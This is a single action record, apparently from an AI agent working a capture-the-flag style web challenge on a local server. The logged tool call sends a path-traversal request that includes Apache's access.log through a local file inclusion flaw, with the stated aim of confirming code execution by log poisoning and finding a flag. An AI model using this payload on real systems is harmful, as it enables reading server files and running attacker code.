# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 通过LFI包含access.log验证日志污染代码执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含flag内容或PHP代码执行结果","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"page=../../../../../../var/log/apache2/access.log","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"human_readable_thought":"通过LFI包含access.log验证日志污染代码执行","identifier":"lfi_include_access_log","next_movements":[{"id":"log_poison_test","op":"doing"}]}
```

